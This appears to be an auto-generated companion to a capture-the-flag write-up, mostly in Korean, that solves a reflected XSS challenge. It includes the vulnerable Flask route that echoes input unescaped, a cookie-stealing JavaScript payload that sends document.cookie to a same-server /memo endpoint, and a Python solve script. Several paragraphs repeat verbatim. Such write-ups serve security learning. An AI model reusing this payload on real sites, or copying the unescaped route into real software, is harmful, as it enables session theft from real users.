# XSS 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-19FA5C46643A3DEC`
> Repository: korkeep/CTF
> Original path: level1/XSS-1/README.md
> Source: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/XSS-1/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF
**Difficulty:** 

## Description

문제 설명: /vuln 엔드포인트에 Reflected XSS가 존재하고, /flag에 payload를 제출하면 서버 내부의 headless Chrome(admin bot)이 flag=FLAG 쿠키를 가진 채 /vuln?param=...을 방문합니다. 외부로 나가는 webhook 없이, 같은 서버의 /memo 전역 변수를 이용해 쿠키를 탈취해야 하는 문제입니다.

## Concept

문제 설명: /vuln 엔드포인트에 Reflected XSS가 존재하고, /flag에 payload를 제출하면 서버 내부의 headless Chrome(admin bot)이 flag=FLAG 쿠키를 가진 채 /vuln?param=...을 방문합니다. 외부로 나가는 webhook 없이, 같은 서버의 /memo 전역 변수를 이용해 쿠키를 탈취해야 하는 문제입니다.

## Objective

Reproduce the documented solution for XSS 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 취약점: Reflected XSS + 동일 오리진 데이터 유출 통로
- 취약점: Reflected XSS + 동일 오리진 데이터 유출 통로** (command 2)
- 취약점: Reflected XSS + 동일 오리진 데이터 유출 통로** (command 3)
- Solve 😈

## Tools

python

## Phases

### analysis: **취약점: Reflected XSS + 동일 오리진 데이터 유출 통로**

/flag는 사용자가 입력한 param을 가지고, FLAG를 쿠키 값으로 가진 bot을 /vuln에 접속시킵니다. 따라서 /vuln에서 실행되는 스크립트는 document.cookie로 flag=DH{...} 값을 읽을 수 있습니다. 다만 외부 webhook 서버가 없으므로, 같은 서버의 /memo 엔드포인트(전역 변수 저장소)를 탈취 통로로 사용합니다.

```python
@app.route("/vuln")
def vuln():
    param = request.args.get("param", "")
    return param   # 필터링/이스케이프 없이 그대로 반환
```

### analysis: **취약점: Reflected XSS + 동일 오리진 데이터 유출 통로** (command 2)

/flag는 사용자가 입력한 param을 가지고, FLAG를 쿠키 값으로 가진 bot을 /vuln에 접속시킵니다. 따라서 /vuln에서 실행되는 스크립트는 document.cookie로 flag=DH{...} 값을 읽을 수 있습니다. 다만 외부 webhook 서버가 없으므로, 같은 서버의 /memo 엔드포인트(전역 변수 저장소)를 탈취 통로로 사용합니다.

```python
check_xss(param, {"name": "flag", "value": FLAG.strip()})
```

### analysis: **취약점: Reflected XSS + 동일 오리진 데이터 유출 통로** (command 3)

/flag는 사용자가 입력한 param을 가지고, FLAG를 쿠키 값으로 가진 bot을 /vuln에 접속시킵니다. 따라서 /vuln에서 실행되는 스크립트는 document.cookie로 flag=DH{...} 값을 읽을 수 있습니다. 다만 외부 webhook 서버가 없으므로, 같은 서버의 /memo 엔드포인트(전역 변수 저장소)를 탈취 통로로 사용합니다.

```python
driver.get("http://127.0.0.1:8000/")
driver.add_cookie(cookie)   # flag=FLAG 쿠키 실제 주입
driver.get(url)             # 쿠키 보유 상태로 /vuln 방문
```

### exploitation: Solve 😈

/flag의 param payload 결과: memo_text에 flag=DH{...} 형태로 FLAG 쿠키 값이 기록됨

Documented artifact:

  document.location = "http://127.0.0.1:8000/memo?memo=" + document.cookie;

### exploitation: Solve 😈 (command 2)

/flag의 param payload 결과: memo_text에 flag=DH{...} 형태로 FLAG 쿠키 값이 기록됨

```python
import requests

base = "http://host:port"
payload = "document.location='http://127.0.0.1:8000/memo?memo='+document.cookie"

# 1. bot이 flag 쿠키를 들고 /vuln 방문 -> /memo로 쿠키 전달
requests.post(f"{base}/flag", data={"param": payload})

# 2. /memo에서 유출된 쿠키(FLAG 포함) 확인
r = requests.get(f"{base}/memo")
print(r.text)
```

## Source

- Repository: `korkeep/CTF`
- Path: `level1/XSS-1/README.md`
- Commit: `14176fddd26a19c2e6e1df0c6d245e02762b2aef`
- URL: https://github.com/korkeep/CTF/blob/14176fddd26a19c2e6e1df0c6d245e02762b2aef/level1/XSS-1/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
